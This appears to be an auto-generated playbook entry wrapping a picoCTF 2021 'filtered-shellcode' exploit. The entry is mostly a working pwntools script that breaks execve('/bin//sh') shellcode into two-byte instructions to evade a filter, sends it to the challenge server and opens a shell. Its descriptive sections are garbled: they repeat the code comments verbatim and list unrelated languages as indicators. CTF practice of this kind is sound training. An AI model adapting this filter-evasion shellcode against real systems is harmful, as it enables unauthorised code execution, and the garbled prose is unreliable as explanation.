# filtered shellcode

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23E8FBDEDF5BAB14`
> Repository: Adamkadaban/CTFs
> Original path: 1.CTFs/PicoCTF 2021/pwn/filtered-shellcode/exploit.py
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/PicoCTF%202021/pwn/filtered-shellcode/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** picoCTF
**Difficulty:** 

## Description

!/bin/python3 # clear XOR for use as temp variable # Loop through hex bytes in instruction # Add byte to temp register # place into cl (the low byte of ecx) # Shift by 8 bytes # We have to shift 1 at a time because doing more # will lead to instructions with sizes of over 2 bytes # delete trailing shifts

## Concept

!/bin/python3 # clear XOR for use as temp variable # Loop through hex bytes in instruction # Add byte to temp register # place into cl (the low byte of ecx) # Shift by 8 bytes # We have to shift 1 at a time because doing more # will lead to instructions with sizes of over 2 bytes # delete trailing shifts

## Objective

Use the documented filtered shellcode script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- filtered shellcode
- binary_exploitation
- PHP
- Python
- .NET

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/bin/python3 # clear XOR for use as temp variable # Loop through hex bytes in instruction # Add byte to temp register # place into cl (the low byte of ecx) # Shift by 8 bytes # We have to shift 1 at a time because doing more # will lead to instructions with sizes of over 2 bytes # delete trailing shifts

**Expected:** The script's inputs and assumptions match the target.

### exploitation: filtered shellcode

Run the documented filtered shellcode script with challenge-specific values.

```python
#!/bin/python3
from pwn import *

p = process('./fun')
p = remote('mercury.picoctf.net', 16460)

def shortenBytes(hexInstructions):
	r = []
	for c in hexInstructions:
		temp = []
		# clear XOR for use as temp variable
		temp.append('xor eax, eax')

		# Loop through hex bytes in instruction
		for bI in range(0, len(c), 2):
			b = c[bI:bI+2]

			# Add byte to temp register
			
			# place into cl (the low byte of ecx)
			temp.append(f'mov cl, 0x{b}')
			temp.append('add eax, ecx')

			# Shift by 8 bytes
			for _ in range(8):
				# We have to shift 1 at a time because doing more
				# will lead to instructions with sizes of over 2 bytes
				temp.append('shl eax, 1')
		# delete trailing shifts
		for _ in range(8):
			del temp[-1]

		r.append("\n".join(temp))
	sp = "\npush eax\nnop\n"
	return sp.join(r) + sp + "xor eax, eax"

# From here: http://shell-storm.org/shellcode/files/shellcode-811.php
shellcode =	f'''
				xor eax, eax
				xor ecx, ecx
				push eax
				nop
				{shortenBytes(["68732f2f", "6e69622f"])}
				mov ebx, esp
				mov ecx, eax
				mov edx, eax
				mov al, 0xb
				int 0x80
				xor eax, eax
				inc eax
				int 0x80
			'''

payload = asm(shellcode)

p.sendline(payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `1.CTFs/PicoCTF 2021/pwn/filtered-shellcode/exploit.py`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/PicoCTF%202021/pwn/filtered-shellcode/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
